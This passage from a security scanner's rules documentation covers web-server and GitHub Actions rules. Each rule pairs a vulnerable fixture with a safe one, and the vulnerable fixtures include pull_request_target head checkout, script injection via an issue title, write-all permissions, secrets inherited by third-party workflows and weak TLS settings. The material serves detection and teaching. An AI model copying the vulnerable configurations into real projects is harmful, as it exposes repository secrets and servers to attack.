        real_ip_recursive on;
        proxy_set_header X-Forwarded-For $remote_addr;
        proxy_pass http://127.0.0.1:8080;
... (truncated; see src/lib/rules/fixtures/webserver-nginx.safe.conf)
```

### SEC_WEBSERVER_UNTRUSTED_PROXY_IP_HEADER

**Proxy Forwarding Client IP Headers Without Trusted-Proxy Limit**

Flags client IP forwarding (`proxy_set_header X-Forwarded-For` / `real_ip_header` without `set_real_ip_from` CIDR restriction in nginx; `RemoteIPHeader` / forwarded `RequestHeader` without `RemoteIPTrustedProxy` in Apache).

- **CWE:** `CWE-348`
- **Severity:** `HIGH`
- **Languages:** Nginx, Apache (.conf)
- **Disable:** `disabledRules: ["SEC_WEBSERVER_UNTRUSTED_PROXY_IP_HEADER"]` (family flag: `webserverRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/webserver-apache.vulnerable.conf`](../src/lib/rules/fixtures/webserver-apache.vulnerable.conf)):

```apache
<VirtualHost *:443>
    ServerName app.example.com
    DocumentRoot /var/www/html

    SSLEngine on
    SSLProtocol all -SSLv2 -SSLv3
    SSLCipherSuite HIGH:RC4:3DES:MD5:!aNULL

    ServerTokens Full
    ServerSignature On

    <Directory /var/www/html/uploads>
        Options +Indexes +FollowSymLinks
    </Directory>

    RemoteIPHeader X-Forwarded-For
    ProxyPass /api http://127.0.0.1:8080/
</VirtualHost>
```

**Safe example** ([`src/lib/rules/fixtures/webserver-apache.safe.conf`](../src/lib/rules/fixtures/webserver-apache.safe.conf)):

```apache
<VirtualHost *:443>
    ServerName app.example.com
    DocumentRoot /var/www/html

    SSLEngine on
    SSLProtocol -all +TLSv1.2 +TLSv1.3
    SSLCipherSuite ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384
    SSLHonorCipherOrder on

    ServerTokens Prod
    ServerSignature Off

    Header always set X-Content-Type-Options "nosniff"
    Header always set X-Frame-Options "DENY"
    Header always set Strict-Transport-Security "max-age=63072000; includeSubDomains"

    <Directory /var/www/html/uploads>
        Options -Indexes +FollowSymLinks
    </Directory>

    RemoteIPHeader X-Forwarded-For
    RemoteIPTrustedProxy 10.0.0.0/8 172.16.0.0/12
    ProxyPass /api http://127.0.0.1:8080/
</VirtualHost>
```

## GitHub Actions Workflows

### WORKFLOW_PULL_REQUEST_TARGET_CHECKOUT

**PR target trigger with PR head checkout**

pull_request_target runs with base repository permissions and secrets; checking out the untrusted PR head allows arbitrary code execution with secret access.

- **CWE:** `CWE-94`
- **Severity:** `CRITICAL`
- **Languages:** GitHub Actions YAML
- **Disable:** `disabledRules: ["WORKFLOW_PULL_REQUEST_TARGET_CHECKOUT"]`

**Vulnerable example** ([`src/lib/rules/fixtures/rule1-pr-target-checkout.vulnerable.yml`](../src/lib/rules/fixtures/rule1-pr-target-checkout.vulnerable.yml)):

```yaml
name: Vulnerable PR Target Workflow
on:
  pull_request_target:
    types: [opened, synchronize]

permissions:
  contents: read

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Checkout PR head
        uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm test
```

**Safe example** ([`src/lib/rules/fixtures/rule1-pr-target-checkout.safe.yml`](../src/lib/rules/fixtures/rule1-pr-target-checkout.safe.yml)):

```yaml
name: Safe PR Target Workflow
on:
  pull_request_target:
    types: [opened, synchronize]

permissions:
  contents: read

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Checkout base branch (safe)
        uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11
      - run: npm test
```

### WORKFLOW_SCRIPT_INJECTION

**Script injection via github.event context**

Direct expansion of untrusted <code v-pre>$&#123;&#123; github.event.* &#125;&#125;</code> inside run: allows attacker-controlled payload to escape string bounds and execute arbitrary commands.

- **CWE:** `CWE-94`
- **Severity:** `HIGH`
- **Languages:** GitHub Actions YAML
- **Disable:** `disabledRules: ["WORKFLOW_SCRIPT_INJECTION"]`

**Vulnerable example** ([`src/lib/rules/fixtures/rule2-script-injection.vulnerable.yml`](../src/lib/rules/fixtures/rule2-script-injection.vulnerable.yml)):

```yaml
name: Vulnerable Script Injection
on:
  issues:
    types: [opened]

permissions:
  issues: read

jobs:
  print-title:
    runs-on: ubuntu-latest
    steps:
      - name: Print issue title
        run: echo "Issue title is ${{ github.event.issue.title }}"
```

**Safe example** ([`src/lib/rules/fixtures/rule2-script-injection.safe.yml`](../src/lib/rules/fixtures/rule2-script-injection.safe.yml)):

```yaml
name: Safe Script Injection Prevention
on:
  issues:
    types: [opened]

permissions:
  issues: read

jobs:
  print-title:
    runs-on: ubuntu-latest
    steps:
      - name: Print issue title safely
        env:
          ISSUE_TITLE: ${{ github.event.issue.title }}
        run: echo "Issue title is $ISSUE_TITLE"
```

### WORKFLOW_UNPINNED_ACTION

**Action not pinned to full commit SHA**

Using mutable tags or branches for third-party actions exposes workflows to supply-chain attacks if the tag is modified or compromised.

- **CWE:** `CWE-829`
- **Severity:** `MEDIUM`
- **Languages:** GitHub Actions YAML
- **Disable:** `disabledRules: ["WORKFLOW_UNPINNED_ACTION"]`

**Vulnerable example** ([`src/lib/rules/fixtures/rule3-unpinned-action.vulnerable.yml`](../src/lib/rules/fixtures/rule3-unpinned-action.vulnerable.yml)):

```yaml
name: Vulnerable Unpinned Action
on:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - name: Checkout with mutable tag
        uses: actions/checkout@v4
      - name: Setup Node with branch ref
        uses: actions/setup-node@main
```

**Safe example** ([`src/lib/rules/fixtures/rule3-unpinned-action.safe.yml`](../src/lib/rules/fixtures/rule3-unpinned-action.safe.yml)):

```yaml
name: Safe Pinned Action
on:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - name: Checkout with full SHA
        uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11 # v4.1.1
      - name: Local action (safe)
        uses: ./.github/actions/custom-linter
```

### WORKFLOW_PERMISSIONS_BROAD_OR_MISSING

**Excessive or missing workflow permissions**

Workflow specifies broad permissions: write-all or omits top-level permissions, inheriting default repository write access.

- **CWE:** `CWE-250`
- **Severity:** `HIGH`
- **Languages:** GitHub Actions YAML
- **Disable:** `disabledRules: ["WORKFLOW_PERMISSIONS_BROAD_OR_MISSING"]`

**Vulnerable example** ([`src/lib/rules/fixtures/rule4-permissions-write-all.vulnerable.yml`](../src/lib/rules/fixtures/rule4-permissions-write-all.vulnerable.yml)):

```yaml
name: Vulnerable Permissions Write-All
on:
  push:
    branches: [main]

permissions: write-all

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11
      - run: npm test
```

**Safe example** ([`src/lib/rules/fixtures/rule4-permissions.safe.yml`](../src/lib/rules/fixtures/rule4-permissions.safe.yml)):

```yaml
name: Safe Explicit Permissions
on:
  push:
    branches: [main]

permissions:
  contents: read
  pull-requests: read

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11
      - run: npm test
```

### WORKFLOW_SECRETS_INHERIT_THIRD_PARTY

**Secrets inherit on third-party reusable workflow**

Passing 'secrets: inherit' to an external reusable workflow transmits all repository secrets to external third-party code.

- **CWE:** `CWE-200`
- **Severity:** `HIGH`
- **Languages:** GitHub Actions YAML
- **Disable:** `disabledRules: ["WORKFLOW_SECRETS_INHERIT_THIRD_PARTY"]`

**Vulnerable example** ([`src/lib/rules/fixtures/rule5-secrets-inherit.vulnerable.yml`](../src/lib/rules/fixtures/rule5-secrets-inherit.vulnerable.yml)):

```yaml
name: Vulnerable Secrets Inherit
on:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  call-external:
    uses: third-party-org/shared-workflows/.github/workflows/deploy.yml@b4ffde65f46336ab88eb53be808477a3936bae11
    secrets: inherit
```

**Safe example** ([`src/lib/rules/fixtures/rule5-secrets-inherit.safe.yml`](../src/lib/rules/fixtures/rule5-secrets-inherit.safe.yml)):

```yaml
name: Safe Secrets Inherit
on:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  call-local:
    uses: ./.github/workflows/local-reusable.yml
    secrets: inherit

  call-external-explicit:
    uses: third-party-org/shared-workflows/.github/workflows/deploy.yml@b4ffde65f46336ab88eb53be808477a3936bae11
    secrets:
      deploy_key: ${{ secrets.DEPLOY_KEY }}
```
